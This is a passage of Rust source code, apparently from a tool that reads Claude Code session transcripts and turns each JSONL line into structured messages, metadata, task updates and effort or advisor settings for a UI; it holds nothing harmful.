//! Claude view: reads the transcript of a Claude Code session (JSONL in `~/.claude/projects`)
//! and streams it as structured messages. The CLI keeps running in its PTY; the UI renders the
//! messages and types into the PTY. Also: the menu the CLI shows on screen (read from the PTY
//! screen so it can be answered with buttons), slash commands, `@` files, uploads and
//! speech-to-text on this computer.

use std::collections::{HashMap, HashSet};
use std::io::{Read, Seek, SeekFrom};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::{AtomicU32, Ordering};
use std::time::{Duration, Instant, SystemTime};

use base64::Engine;
use na_protocol::*;
use parking_lot::Mutex;
use serde_json::{Value, json};
use tokio::sync::broadcast;

use crate::core::{Core, err, now_ms};
use crate::cv_ask::{self, Asks};
use crate::cv_parse::{self, QueueOp, ShellLine};
use crate::cv_tasks::{self, Tasks};
use crate::{cv_commands, cv_image, cv_screen};

/// How much of the end of a big transcript is read at first.
const INITIAL_BYTES: u64 = 3 << 20;
/// Messages sent on attach / per history page.
const PAGE: usize = 120;
/// Messages kept in memory per session.
const KEEP: usize = 1200;
const MAX_TEXT: usize = 12_000;
const MAX_FIELD: usize = 30_000;
/// Uploads: size limit (decoded) and how long they are kept.
const MAX_UPLOAD: usize = 12 << 20;
const UPLOAD_TTL: Duration = Duration::from_secs(7 * 24 * 3600);
const STT_KEEP: Duration = Duration::from_secs(300);
/// How much later than its dialog a hook may come.
const HOOK_LATE: Duration = Duration::from_millis(300);

/// Biggest file `cv_file` / `cv_task_output` return.
const MAX_READ: u64 = 512 << 10;
/// How often the subagent files next to a transcript are looked at.
const SCAN_EVERY: Duration = Duration::from_millis(1500);
/// Task list updates are sent at most this often.
const TASKS_EVERY: Duration = Duration::from_millis(500);

#[derive(Default)]
pub struct ClaudeView {
    tails: Mutex<HashMap<Id, Arc<Tail>>>,
    /// Read-only streams of subagent transcripts, by session and agent id.
    subs: Mutex<HashMap<(Id, String), Arc<Tail>>>,
    stt: Mutex<Option<(Arc<na_voice::stt::Stt>, Instant)>>,
    /// One `cv_action` at a time per session, so two actions never interleave their keys.
    pub(crate) action_locks: Mutex<HashMap<Id, Arc<tokio::sync::Mutex<()>>>>,
    /// The thread of `cv_watch`, to be woken.
    watcher: Mutex<Option<std::thread::Thread>>,
}

impl ClaudeView {
    /// The session is a Claude Code session the view knows (hooks or an attach created its tail).
    pub fn has_tail(&self, sid: &Id) -> bool {
        self.tails.lock().contains_key(sid)
    }

    /// Running subagents per Claude Code session, as hooks and attaches last saw them (Discord card).
    pub fn subagents_running(&self) -> HashMap<Id, u32> {
        let tails: Vec<(Id, Arc<Tail>)> = self.tails.lock().iter().map(|(k, v)| (k.clone(), v.clone())).collect();
        tails
            .into_iter()
            .map(|(sid, t)| {
                // This runs on the async tick: never wait while the Claude view thread reads a
                // transcript or scans subagent files under this lock; the last count stands in.
                let n = match t.st.try_lock() {
                    Some(st) => {
                        let n = st.tasks.agents_running();
                        t.agents.store(n, Ordering::Relaxed);
                        n
                    }
                    None => t.agents.load(Ordering::Relaxed),
                };
                (sid, n)
            })
            .filter(|(_, n)| *n > 0)
            .collect()
    }
}

pub(crate) struct Tail {
    tx: broadcast::Sender<CvEvent>,
    st: Mutex<TailState>,
    /// Running subagents when `subagents_running` last got the lock.
    agents: AtomicU32,
}

#[derive(Default)]
struct TailState {
    path: Option<PathBuf>,
    /// Bytes of the file consumed (whole lines only).
    offset: u64,
    /// Older content exists before the first loaded line.
    more: bool,
    started: bool,
    msgs: Vec<CvMessage>,
    by_id: HashMap<String, usize>,
    meta: CvMeta,
    prompt: Option<CvPrompt>,
    skills: HashMap<String, String>,
    /// The effort came from the session itself (transcript or screen), not the settings default.
    effort_seen: bool,
    /// The last effort read off the screen: only a change there overrides the transcript.
    screen_effort: Option<String>,
    /// The advisor came from the session itself, not the settings default.
    advisor_seen: bool,
    /// A subagent transcript: its lines are all `isSidechain`.
    sidechain: bool,
    tasks: Tasks,
    /// TaskCreate calls waiting for their id.
    todo_pending: Vec<(String, usize)>,
    /// AskUserQuestion / ExitPlanMode calls without a result yet: what the menu on screen is about.
    asking: Vec<(String, String, Value)>,
    /// What waits for an answer, and which of it the dialog on the screen is about.
    asks: Asks,
    /// A dialog that was seen and not told yet (`news`).
    held: bool,
    /// The last message a client sent through `Core::cv_send`: its words in the CLI's own text field are ours.
    mine: Option<String>,
    /// The last statusline input (its fields survive a reload of the transcript).
    status: Option<Value>,
    spinner_seen: Option<Instant>,
    pending_checkpoints: HashSet<String>,
}

/// What one transcript line means.
#[derive(Default, Debug)]
pub struct Parsed {
    pub msg: Option<CvMessage>,
    pub mode: Option<String>,
    pub title: Option<String>,
    pub context: Option<u64>,
    pub model: Option<String>,
    /// `Some("")`: back to the default (`/effort auto`).
    pub effort: Option<String>,
    pub skills: Vec<(String, String)>,
    /// `/rename` (custom title).
    pub session_name: Option<String>,
    pub plan_file: Option<String>,
    pub queue: Option<QueueOp>,
    /// Tool calls of an assistant line: (id, name, input).
    pub tool_uses: Vec<(String, String, Value)>,
    /// Tool results of a user line: (tool_use_id, toolUseResult, is_error).
    pub tool_results: Vec<(String, Value, bool)>,
    /// A `task_status` attachment.
    pub task_status: Option<Value>,
    /// Output of a `!` command for the input line with this uuid: (parent uuid, stdout, stderr).
    pub shell_out: Option<(String, Option<String>, Option<String>)>,
    /// A file checkpoint for the user message with this uuid.
    pub checkpoint: Option<String>,
    /// The advisor changed: its model or name, `Some("")` when switched off.
    pub advisor: Option<String>,
    /// `/effort ultracode on|off`, or the CLI entering ultracode.
    pub ultracode: Option<bool>,
}

/// Effort levels Claude Code takes, lowest first.
pub const EFFORTS: &[&str] = &["low", "medium", "high", "xhigh", "max"];

/// The effort a `/effort` output sets: "Set effort level to high (this session only): …",
/// "… Effort stays high.", "Effort level set to auto" (→ `""`, the default again).
pub fn effort_from_output(out: &str) -> Option<String> {
    let lower = out.to_lowercase();
    for key in ["set effort level to ", "effort level set to ", "effort stays "] {
        if let Some(i) = lower.find(key) {
            let word: String = lower[i + key.len()..].chars().take_while(|c| c.is_ascii_alphanumeric()).collect();
            if EFFORTS.contains(&word.as_str()) {
                return Some(word);
            }
            if word == "auto" || word == "default" {
                return Some(String::new());
            }
        }
    }
    None
}

/// The advisor a `/advisor` output sets: "Advisor set to Fable 5.2" → "Fable 5.2", "Advisor disabled" → "".
pub fn advisor_from_output(out: &str) -> Option<String> {
    let t = out.trim();
    if let Some(rest) = t.strip_prefix("Advisor set to ") {
        let name = rest.lines().next().unwrap_or("").trim().trim_end_matches('.');
        return (!name.is_empty()).then(|| name.to_string());
    }
    t.starts_with("Advisor disabled").then(String::new)
}

/// The advisor new sessions start with (`advisorModel` in Claude Code's settings).
pub fn settings_advisor(dir: &Path) -> Option<String> {
    let text = std::fs::read_to_string(dir.join("settings.json")).ok()?;
    let v: Value = serde_json::from_str(&text).ok()?;
    v["advisorModel"].as_str().map(str::to_string)
}

/// The effort in the CLI's status line ("◐ medium · /effort").
pub fn detect_effort(screen: &str) -> Option<&'static str> {
    screen.lines().find_map(|l| {
        let before = &l[..l.find("/effort")?];
        let word = before.trim_end().trim_end_matches('·').trim_end().rsplit(|c: char| c.is_whitespace()).next()?.to_lowercase();
        EFFORTS.iter().find(|e| **e == word).copied()
    })
}

/// The default effort for `model` in Claude Code's settings (`modelSettings.<model>.effortLevel`, then `effortLevel`).
pub fn settings_effort(dir: &Path, model: Option<&str>) -> Option<String> {
    let text = std::fs::read_to_string(dir.join("settings.json")).ok()?;
    let v: Value = serde_json::from_str(&text).ok()?;
    let per_model = model.and_then(|m| v["modelSettings"][m]["effortLevel"].as_str());
    per_model.or(v["effortLevel"].as_str()).filter(|e| EFFORTS.contains(e)).map(str::to_string)
}

fn clip(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        return s.to_string();
    }
    let head: String = s.chars().take(max).collect();
    format!("{head}\n… ({} more characters)", s.chars().count() - max)
}

/// Big strings inside tool input (file contents) are shortened.
fn clip_value(v: &Value) -> Value {
    match v {
        Value::String(s) => Value::String(clip(s, MAX_FIELD)),
        Value::Array(a) => Value::Array(a.iter().map(clip_value).collect()),
        Value::Object(o) => Value::Object(o.iter().map(|(k, v)| (k.clone(), clip_value(v))).collect()),
        o => o.clone(),
    }
}

fn millis(v: &Value) -> i64 {
    v["timestamp"].as_str().and_then(|t| chrono::DateTime::parse_from_rfc3339(t).ok()).map(|d| d.timestamp_millis()).unwrap_or(0)
}

fn strip_ansi(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        if c == '\x1b' {
            if it.peek() == Some(&'[') {
                it.next();
                for c in it.by_ref() {
                    if c.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn between<'a>(s: &'a str, open: &str, close: &str) -> Option<&'a str> {
    let a = s.find(open)? + open.len();
    let b = s[a..].find(close)? + a;
    Some(&s[a..b])
}

/// A tool result's text and its images (by reference, see `cv_image`). `images`: the line's
/// image blocks (`cv_image::images_in`), `off`: the line's position.
fn tool_result_content(c: &Value, images: &[&Value], off: u64) -> (String, Vec<CvImage>) {
    match c {
        Value::String(s) => (clip(s, MAX_TEXT), vec![]),
        Value::Array(a) => {
            let mut refs = vec![];
            let text = a
                .iter()
                .map(|b| match b["type"].as_str() {
                    Some("text") => b["text"].as_str().unwrap_or("").to_string(),
                    Some("image") => match cv_image::index_of(images, b).and_then(|n| cv_image::image_ref(b, off, n)) {
                        Some(r) => {
                            refs.push(r);
                            String::new()
                        }
                        None => "[image]".to_string(),
                    },
                    _ => String::new(),
                })
                .filter(|s| !s.is_empty())
                .collect::<Vec<_>>()
                .join("\n");
            (clip(&text, MAX_TEXT), refs)
        }
        _ => (String::new(), vec![]),
    }
}

/// One transcript line → message / metadata. `off` is the line's position in the file.
#[cfg(test)]
pub fn parse_line(v: &Value, off: u64) -> Parsed {
    parse_line_in(v, off, false)
}

/// As `parse_line`; `sidechain`: the file is a subagent's transcript (all its lines are sidechain lines).
pub fn parse_line_in(v: &Value, off: u64, sidechain: bool) -> Parsed {
    let mut p = Parsed::default();
    let ty = v["type"].as_str().unwrap_or("");
    let uuid = v["uuid"].as_str().unwrap_or("").to_string();
    let sys = |kind: &str, blocks: Vec<CvBlock>| CvMessage {
        i: off,
        id: uuid.clone(),
        role: CvRole::System,
        ts: millis(v),
        kind: Some(kind.into()),
        blocks,
        ..Default::default()
    };
    if !sidechain && v["isSidechain"].as_bool() == Some(true) {
        return p;
    }
    match ty {
        "permission-mode" => p.mode = v["permissionMode"].as_str().map(str::to_string),
        "ai-title" => p.title = v["aiTitle"].as_str().map(str::to_string),
        "custom-title" => p.session_name = v["customTitle"].as_str().or(v["title"].as_str()).map(str::to_string),
        "queue-operation" => p.queue = cv_parse::queue_op(v),
        "file-history-snapshot" => {
            let backups = v["snapshot"]["trackedFileBackups"].as_object().is_some_and(|o| !o.is_empty());
            if backups {
                p.checkpoint = v["messageId"].as_str().map(str::to_string);
            }
        }
        "attachment" => {
            let a = &v["attachment"];
            match a["type"].as_str().unwrap_or("") {
                "skill_listing" => {
                    if let Some(c) = a["content"].as_str() {
                        for line in c.lines() {
                            if let Some(rest) = line.strip_prefix("- ")
                                && let Some((n, d)) = rest.split_once(": ")
                            {
                                p.skills.push((n.trim().to_string(), d.trim().to_string()));
                            }
                        }
                    }
                }
                "task_status" => p.task_status = Some(a.clone()),
                // Present when the advisor is offered to this model; `toolChange` says whether it came or went.
                "advisor_tool" => {
                    let on = a["available"].as_bool() != Some(false) && a["toolChange"].as_str() != Some("remove");
                    p.advisor = Some(if on { a["model"].as_str().unwrap_or("").to_string() } else { String::new() });
                }
                "ultra_effort_enter" => p.ultracode = Some(true),
                "plan_mode" | "plan_mode_exit" | "plan_mode_reentry" => {
                    p.plan_file = a["planFilePath"].as_str().filter(|f| !f.is_empty()).map(str::to_string)
                }
                _ => {
                    if let Some(b) = cv_parse::hook_attachment(a) {
                        p.msg = Some(sys("hook", vec![b]));
                    }
                }
            }
        }
        "system" => {
            let sub = v["subtype"].as_str().unwrap_or("");
            let text = v["content"].as_str().unwrap_or("");
            let (kind, text) = match sub {
                "compact_boundary" => {
                    let m = &v["compactMetadata"];
                    let block =
                        CvBlock::Compact { trigger: m["trigger"].as_str().map(str::to_string), pre_tokens: m["preTokens"].as_u64() };
                    p.msg = Some(sys("compact", vec![CvBlock::Text { text: "Conversation compacted".into() }, block]));
                    return p;
                }
                "turn_duration" => {
                    let Some(ms) = v["durationMs"].as_u64() else { return p };
                    p.msg = Some(sys("duration", vec![CvBlock::Duration { ms, messages: v["messageCount"].as_u64().map(|n| n as u32) }]));
                    return p;
                }
                "stop_hook_summary" => {
                    if let Some(b) = cv_parse::stop_hook_summary(v) {
                        p.msg = Some(sys("hook", vec![b]));
                    }
                    return p;
                }
                "informational" | "scheduled_task_fire" | "bridge_status" | "api_error" | "away_summary" if !text.is_empty() => {
                    ("notice", text.to_string())
                }
                "local_command" => {
                    let out =
                        strip_ansi(between(text, "<local-command-stdout>", "</local-command-stdout>").unwrap_or(text)).trim().to_string();
                    if out.is_empty() {
                        return p;
                    }
                    p.effort = effort_from_output(&out);
                    p.advisor = advisor_from_output(&out);
                    ("output", out)
                }
                _ => return p,
            };
            p.msg = Some(sys(kind, vec![CvBlock::Text { text: clip(&text, MAX_TEXT) }]));
        }
        "assistant" => {
            let m = &v["message"];
            if let Some(e) = cv_parse::api_error(v) {
                p.msg = Some(sys("error", vec![e]));
                return p;
            }
            let model = m["model"].as_str().filter(|m| !m.starts_with('<')).map(str::to_string);
            if let Some(u) = m.get("usage").filter(|u| u.is_object()) {
                let n = |k: &str| u[k].as_u64().unwrap_or(0);
                let total = n("input_tokens") + n("cache_read_input_tokens") + n("cache_creation_input_tokens");
                if total > 0 {
                    p.context = Some(total);
                }
            }
            p.model = model.clone();
            let think_ms = v["thinkingDurationMs"].as_u64();
            // Who advised in this turn (its usage lists an `advisor_message` iteration).
            let advisor_model = m["usage"]["iterations"]
                .as_array()
                .and_then(|its| its.iter().find(|i| i["type"] == "advisor_message"))
                .and_then(|i| i["model"].as_str())
                .map(str::to_string);
            let mut blocks = vec![];
            for b in m["content"].as_array().into_iter().flatten() {
                match b["type"].as_str() {
                    Some("text") => {
                        let t = b["text"].as_str().unwrap_or("");
                        if !t.trim().is_empty() && t.trim() != "No response requested." {
                            blocks.push(CvBlock::Text { text: t.to_string() });
                        }
                    }
                    Some("thinking") => {
                        blocks.push(CvBlock::Thinking { text: b["thinking"].as_str().unwrap_or("").to_string(), ms: think_ms })
                    }
                    Some("server_tool_use") if b["name"] == "advisor" => blocks.push(CvBlock::Advisor {
                        id: b["id"].as_str().unwrap_or("").to_string(),
                        status: "advising".into(),
                        model: advisor_model.clone(),
                    }),
                    Some(t @ ("advisor_tool_result" | "advisor_tool_result_error")) => {
                        let failed = t.ends_with("_error") || b["content"]["type"].as_str().is_some_and(|c| c.contains("error"));
                        blocks.push(CvBlock::Advisor {
                            id: b["tool_use_id"].as_str().unwrap_or("").to_string(),
                            status: if failed { "unavailable" } else { "reviewed" }.into(),
                            model: advisor_model.clone(),
                        })
                    }
                    Some("tool_use") => {
                        let (id, name) = (b["id"].as_str().unwrap_or("").to_string(), b["name"].as_str().unwrap_or("").to_string());
                        let input = clip_value(&b["input"]);
                        p.tool_uses.push((id.clone(), name.clone(), input.clone()));
                        blocks.push(CvBlock::ToolUse { id, name, input });
                    }
                    _ => {}
                }
            }
            blocks.extend(cv_parse::refusal(m));
            if blocks.is_empty() {
                return p;
            }
            let id = m["id"].as_str().or(v["uuid"].as_str()).unwrap_or("").to_string();
            p.msg = Some(CvMessage { i: off, id, role: CvRole::Assistant, ts: millis(v), model, kind: None, blocks, ..Default::default() });
        }
        "user" => {
            let id = uuid.clone();
            let c = &v["message"]["content"];
            if v["isMeta"].as_bool() == Some(true) {
                // Only messages from another agent; the rest is the CLI talking to the model.
                let o = &v["origin"];
                if o["kind"] == "peer" {
                    let text = o["body"].as_str().or(c.as_str()).unwrap_or("").to_string();
                    if !text.trim().is_empty() {
                        let mut m = sys("peer", vec![CvBlock::Text { text: clip(&text, MAX_TEXT) }]);
                        m.from = o["senderTaskId"].as_str().or(o["from"].as_str()).map(str::to_string);
                        m.from_name = o["name"].as_str().or(o["from"].as_str()).map(str::to_string);
                        p.msg = Some(m);
                    }
                }
                return p;
            }
            let mk = |kind: Option<&str>, blocks: Vec<CvBlock>| CvMessage {
                i: off,
                id: id.clone(),
                role: CvRole::User,
                ts: millis(v),
                model: None,
                kind: kind.map(str::to_string),
                blocks,
                ..Default::default()
            };
            // A one-text-block array reads like a string.
            let single = c.as_array().filter(|a| a.len() == 1 && a[0]["type"] == "text").and_then(|a| a[0]["text"].as_str());
            if let Some(s) = c.as_str().or(single) {
                if v["isCompactSummary"].as_bool() == Some(true) {
                    p.msg = Some(mk(Some("summary"), vec![CvBlock::Text { text: clip(s, MAX_TEXT) }]));
                } else if s.trim_start().starts_with("<task-notification>") {
                    if let Some(b) = cv_parse::task_notification(s) {
                        p.msg = Some(sys("task", vec![b]));
                    }
                } else if let Some(sh) = cv_parse::shell_line(s) {
                    match sh {
                        ShellLine::Input(command) => {
                            p.msg = Some(mk(Some("shell"), vec![CvBlock::Shell { command, stdout: None, stderr: None }]))
                        }
                        ShellLine::Output { stdout, stderr } => {
                            p.shell_out = Some((v["parentUuid"].as_str().unwrap_or("").to_string(), stdout.clone(), stderr.clone()));
                            p.msg = Some(mk(Some("shell"), vec![CvBlock::Shell { command: String::new(), stdout, stderr }]));
                        }
                    }
                } else if let Some(name) = between(s, "<command-name>", "</command-name>") {
                    let args = between(s, "<command-args>", "</command-args>").unwrap_or("").trim();
                    let line = if args.is_empty() { name.to_string() } else { format!("{name} {args}") };
                    if name == "/effort"
                        && let Some(rest) = args.strip_prefix("ultracode")
                    {
                        p.ultracode = match rest.trim() {
                            "on" => Some(true),
                            "off" => Some(false),
                            _ => None,
                        };
                    }
                    p.msg = Some(mk(Some("command"), vec![CvBlock::Text { text: line }]));
                } else if let Some(out) = between(s, "<local-command-stdout>", "</local-command-stdout>") {
                    let out = strip_ansi(out).trim().to_string();
                    p.effort = effort_from_output(&out);
                    p.advisor = advisor_from_output(&out);
                    if !out.is_empty() {
                        p.msg = Some(mk(Some("output"), vec![CvBlock::Text { text: clip(&out, MAX_TEXT) }]));
                    }
                } else if s.starts_with("[Request interrupted") {
                    p.msg = Some(sys("notice", vec![CvBlock::Text { text: "Interrupted".into() }]));
                } else if !s.trim().is_empty() && !s.starts_with("<system-reminder>") {
                    let blocks = cv_parse::split_pasted(s).unwrap_or_else(|| vec![CvBlock::Text { text: s.to_string() }]);
                    p.msg = Some(mk(None, blocks));
                }
            } else if let Some(a) = c.as_array() {
                let images = cv_image::images_in(c);
                let results = a.iter().filter(|b| b["type"] == "tool_result").count();
                let mut blocks = vec![];
                for b in a {
                    match b["type"].as_str() {
                        Some("text") => {
                            let t = b["text"].as_str().unwrap_or("");
                            if !t.trim().is_empty() && !t.starts_with("<system-reminder>") && !t.starts_with("[Request interrupted") {
                                match cv_parse::split_pasted(t) {
                                    Some(bs) => blocks.extend(bs),
                                    None => blocks.push(CvBlock::Text { text: t.to_string() }),
                                }
                            } else if t.starts_with("[Request interrupted") {
                                p.msg = Some(sys("notice", vec![CvBlock::Text { text: "Interrupted".into() }]));
                                return p;
                            }
                        }
                        Some("image") => blocks.push(CvBlock::Image {
                            media_type: b["source"]["media_type"].as_str().unwrap_or("image").to_string(),
                            image: cv_image::index_of(&images, b).and_then(|n| cv_image::image_ref(b, off, n)),
                            url: cv_image::image_url(b),
                        }),
                        Some("tool_result") => {
                            let (text, images) = tool_result_content(&b["content"], &images, off);
                            let stopped = text.starts_with("[Tool call interrupted") || text.starts_with("[Request interrupted");
                            let tool_use_id = b["tool_use_id"].as_str().unwrap_or("").to_string();
                            let is_error = !stopped && b["is_error"].as_bool().unwrap_or(false);
                            // `toolUseResult` belongs to the line: only clear with one result in it.
                            let r = if results == 1 { v["toolUseResult"].clone() } else { Value::Null };
                            p.tool_results.push((tool_use_id.clone(), r.clone(), is_error));
                            blocks.push(CvBlock::ToolResult {
                                tool_use_id,
                                text: if stopped { "Interrupted by user".into() } else { text },
                                is_error,
                                images,
                                meta: cv_parse::tool_meta(&r),
                            })
                        }
                        _ => {}
                    }
                }
                if !blocks.is_empty() {
                    p.msg = Some(mk(None, blocks));
                }
            }
        }
        _ => {}
    }
    p
}

impl TailState {
    /// Adds a message; an existing id (an assistant message arrives block by block) is extended.
    fn add(&mut self, mut m: CvMessage) -> CvMessage {
        if let Some(&ix) = self.by_id.get(&m.id)
            && !m.id.is_empty()
        {
            let cur = &mut self.msgs[ix];
            for b in m.blocks.drain(..) {
                if !cur.blocks.contains(&b) {
                    cur.blocks.push(b);
                }
            }
            return cur.clone();
        }
        if !m.id.is_empty() {
            self.by_id.insert(m.id.clone(), self.msgs.len());
        }
        self.msgs.push(m.clone());
        if self.msgs.len() > KEEP {
            self.msgs.drain(..KEEP / 4);
            self.more = true;
            self.by_id = self.msgs.iter().enumerate().filter(|(_, m)| !m.id.is_empty()).map(|(i, m)| (m.id.clone(), i)).collect();
        }
        m
    }

    /// The effort shown on the screen: a new value there wins (the CLI's status line is live).
    fn see_effort(&mut self, effort: Option<&str>) -> bool {
        let Some(e) = effort else { return false };
        if self.screen_effort.as_deref() == Some(e) {
            return false;
        }
        self.screen_effort = Some(e.to_string());
        self.effort_seen = true;
        let changed = self.meta.effort.as_deref() != Some(e);
        self.meta.effort = Some(e.to_string());
        changed
    }

    /// Feeds whole lines starting at file position `base`.
    fn feed(&mut self, data: &[u8], base: u64) -> (Vec<CvEvent>, bool) {
        let mut events = vec![];
        let mut meta_changed = false;
        let mut pos = 0usize;
        while let Some(nl) = data[pos..].iter().position(|b| *b == b'\n') {
            let line = &data[pos..pos + nl];
            let off = base + pos as u64;
            pos += nl + 1;
            if line.is_empty() || line.len() > 12 << 20 {
                continue;
            }
            let Ok(v) = serde_json::from_slice::<Value>(line) else { continue };
            let p = parse_line_in(&v, off, self.sidechain);
            let ts = millis(&v);
            if let Some(m) = p.mode {
                meta_changed |= self.meta.mode.as_ref() != Some(&m);
                self.meta.mode = Some(m);
            }
            if let Some(t) = p.title {
                meta_changed |= self.meta.title.as_ref() != Some(&t);
                self.meta.title = Some(t);
            }
            if let Some(t) = p.session_name {
                meta_changed |= self.meta.session_name.as_ref() != Some(&t);
                self.meta.session_name = Some(t);
            }
            if let Some(f) = p.plan_file {
                meta_changed |= self.meta.plan_file.as_ref() != Some(&f);
                self.meta.plan_file = Some(f);
            }
            if let Some(m) = p.model {
                meta_changed |= self.meta.model.as_ref() != Some(&m);
                self.meta.model = Some(m);
            }
            if let Some(c) = p.context {
                meta_changed |= self.meta.context_tokens != Some(c);
                self.meta.context_tokens = Some(c);
            }
            if let Some(e) = p.effort {
                self.effort_seen = !e.is_empty();
                let e = Some(e).filter(|e| !e.is_empty());
                meta_changed |= self.meta.effort != e;
                self.meta.effort = e;
            }
            if let Some(a) = p.advisor {
                self.advisor_seen = true;
                let a = Some(a);
                meta_changed |= self.meta.advisor != a;
                self.meta.advisor = a;
            }
            if let Some(u) = p.ultracode {
                meta_changed |= self.meta.ultracode != Some(u);
                self.meta.ultracode = Some(u);
            }
            for (n, d) in p.skills {
                self.skills.insert(n, d);
            }
            match p.queue {
                Some(QueueOp::Add(text)) => {
                    self.meta.queued.push(CvQueued { text: clip(&text, 2000), ts });
                    if self.meta.queued.len() > 50 {
                        self.meta.queued.remove(0);
                    }
                    meta_changed = true;
                }
                Some(QueueOp::Take(text)) if !self.meta.queued.is_empty() => {
                    let ix = text.and_then(|t| self.meta.queued.iter().position(|q| q.text == clip(&t, 2000))).unwrap_or(0);
                    self.meta.queued.remove(ix);
                    meta_changed = true;
                }
                _ => {}
            }
            // The owner spoke: whatever was asked before that is over, answered or not (a killed session).
            if p.tool_uses.is_empty()
                && p.tool_results.is_empty()
                && p.msg.as_ref().is_some_and(|m| m.role == CvRole::User && m.kind.is_none())
            {
                self.asking.clear();
            }
            if !self.sidechain {
                for (id, name, input) in &p.tool_uses {
                    self.tasks.tool_use(name, id, input, ts);
                    if let Some(op) = cv_parse::todo_from_tool_use(name, id, input) {
                        cv_parse::apply_todo(&mut self.meta.todos, &mut self.todo_pending, op);
                        meta_changed = true;
                    }
                    if matches!(name.as_str(), "AskUserQuestion" | "ExitPlanMode") {
                        self.asking.push((id.clone(), name.clone(), input.clone()));
                        if self.asking.len() > 8 {
                            self.asking.remove(0);
                        }
                    }
                }
                for (tool_use_id, r, is_error) in &p.tool_results {
                    self.tasks.tool_result(tool_use_id, r, *is_error, ts);
                    for b in p.msg.iter().flat_map(|m| &m.blocks) {
                        if let CvBlock::ToolResult { tool_use_id: of, text, .. } = b
                            && of == tool_use_id
                        {
                            self.tasks.background_note(of, text);
                        }
                    }
                    if let Some(op) = cv_parse::todo_created(tool_use_id, r) {
                        cv_parse::apply_todo(&mut self.meta.todos, &mut self.todo_pending, op);
                        meta_changed = true;
                    }
                    self.asking.retain(|(id, _, _)| id != tool_use_id);
                    self.asks.finished(Some(tool_use_id), "", &Value::Null);
                }
                if let Some(a) = &p.task_status {
                    self.tasks.status_attachment(a);
                }
                if v["type"] == "system" && v["subtype"] == "scheduled_task_fire" {
                    self.tasks.loop_fired(&v, ts);
                }
                if v["type"] == "system" && v["subtype"] == "turn_duration" {
                    self.tasks.turn_ended(ts);
                }
                if let Some(m) = &p.msg
                    && let Some(b @ CvBlock::TaskNote { .. }) = m.blocks.first()
                {
                    self.tasks.note(b, ts);
                }
            }
            if let Some(id) = p.checkpoint {
                match self.by_id.get(&id).copied() {
                    Some(ix) if self.msgs[ix].checkpoint.is_none() => {
                        self.msgs[ix].checkpoint = Some(true);
                        events.push(CvEvent::Upsert { message: self.msgs[ix].clone() });
                    }
                    Some(_) => {}
                    None => self.checkpoints_ahead(id),
                }
            }
            // `!` output: into the input's message when it is loaded.
            if let Some((parent, stdout, stderr)) = &p.shell_out
                && let Some(&ix) = self.by_id.get(parent)
                && let Some(CvBlock::Shell { stdout: o, stderr: e, .. }) = self.msgs[ix].blocks.first_mut()
            {
                *o = stdout.clone();
                *e = stderr.clone();
                events.push(CvEvent::Upsert { message: self.msgs[ix].clone() });
                continue;
            }
            if let Some(mut m) = p.msg {
                if m.role == CvRole::User && m.kind.is_none() {
                    if self.pending_checkpoints.remove(&m.id) {
                        m.checkpoint = Some(true);
                    }
                    // A queued message was delivered.
                    if let Some(CvBlock::Text { text }) = m.blocks.first()
                        && let Some(ix) = self.meta.queued.iter().position(|q| text.trim() == q.text.trim())
                    {
                        self.meta.queued.remove(ix);
                        meta_changed = true;
                    }
                }
                let full = self.add(m);
                events.push(CvEvent::Upsert { message: full });
            }
        }
        self.offset = base + pos as u64;
        // Not set in this session: the default from the settings, for the model in use.
        if !self.effort_seen
            && let Some(dir) = self.path.as_deref().and_then(config_of).or_else(claude_dir)
        {
            let e = settings_effort(&dir, self.meta.model.as_deref());
            meta_changed |= self.meta.effort != e;
            self.meta.effort = e;
        }
        if !self.advisor_seen
            && !self.sidechain
            && let Some(dir) = self.path.as_deref().and_then(config_of).or_else(claude_dir)
        {
            let a = settings_advisor(&dir);
            meta_changed |= self.meta.advisor != a;
            self.meta.advisor = a;
        }
        let running = (!self.tasks.is_empty()).then(|| self.tasks.running());
        if self.meta.tasks_running != running {
            self.meta.tasks_running = running;
            meta_changed = true;
        }
        (events, meta_changed)
    }

    /// A checkpoint line can come before its message.
    fn checkpoints_ahead(&mut self, id: String) {
        if self.pending_checkpoints.len() > 500 {
            self.pending_checkpoints.clear();
        }
        self.pending_checkpoints.insert(id);
    }

    fn page(&self) -> Vec<CvMessage> {
        self.msgs[self.msgs.len().saturating_sub(PAGE)..].to_vec()
    }
    fn more_before(&self) -> bool {
        self.more || self.msgs.len() > PAGE
    }

    /// Reads what was appended (or loads the end of the file the first time).
    fn poll(&mut self) -> Vec<CvEvent> {
        let Some(path) = self.path.clone() else { return vec![] };
        let Ok(mut f) = std::fs::File::open(&path) else { return vec![] };
        let Ok(len) = f.metadata().map(|m| m.len()) else { return vec![] };
        let mut events = vec![];
        let mut reset = false;
        if !self.started || len < self.offset {
            reset = true;
            let start = len.saturating_sub(INITIAL_BYTES);
            self.msgs.clear();
            self.by_id.clear();
            self.skills.clear();
            self.meta = CvMeta {
                transcript: path.file_name().map(|n| n.to_string_lossy().into_owned()),
                actions: (!self.sidechain).then_some(true),
                ..Default::default()
            };
            self.effort_seen = false;
            self.screen_effort = None;
            self.advisor_seen = false;
            self.tasks = Tasks::default();
            self.todo_pending.clear();
            self.asking.clear();
            self.pending_checkpoints.clear();
            if let Some(st) = self.status.clone() {
                apply_status(&mut self.meta, &st);
            }
            self.more = start > 0;
            self.offset = start;
            self.started = true;
            if start > 0 {
                // Begin at a whole line.
                let mut buf = vec![0u8; 64 << 10];
                let _ = f.seek(SeekFrom::Start(start));
                let n = f.read(&mut buf).unwrap_or(0);
                self.offset = start + buf[..n].iter().position(|b| *b == b'\n').map(|i| i as u64 + 1).unwrap_or(0);
                // The skill list comes early in a session: read it from the part not loaded.
                for (n, d) in head_skills(&mut f, start) {
                    self.skills.entry(n).or_insert(d);
                }
            }
        }
        if len <= self.offset && !reset {
            return events;
        }
        let mut data = Vec::with_capacity((len - self.offset.min(len)) as usize);
        if f.seek(SeekFrom::Start(self.offset)).is_err() || f.take(len - self.offset.min(len)).read_to_end(&mut data).is_err() {
            return events;
        }
        let base = self.offset;
        let (evs, meta_changed) = self.feed(&data, base);
        if reset {
            // Skills seen while loading are reachable through `cv_commands`; send one reset.
